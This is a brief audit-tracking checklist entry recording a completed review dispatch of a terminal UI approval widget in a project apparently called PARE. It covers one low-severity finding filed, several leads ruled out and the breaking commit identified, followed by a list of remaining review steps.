- [x] `pare/tui/widgets/approval.py` p5(1)=1 (+10 reflow-recovered = 11) — dispatch 51 DONE: **W9** filed (Low), 11 leads ruled out, zero behavioural findings; X1/X4 fenced as settled and correctly not re-filed; Q-D walked five exit routes and found no silent wait (bounded 120 s). Reviewer's F1+F2 merged into W9, widened by synthesis to `pare/agent.py:515`, exact-when-written proven at agent_core v1.10.0, and the breaking commit identified as PARE `49ba3bc`

Then (steps 3–8): ordering walks, tests, drift checks, docs-vs-code, X
surface walk, p6 analytical pass, p5-rejects manual review, final numbering
+ dedup + commit.
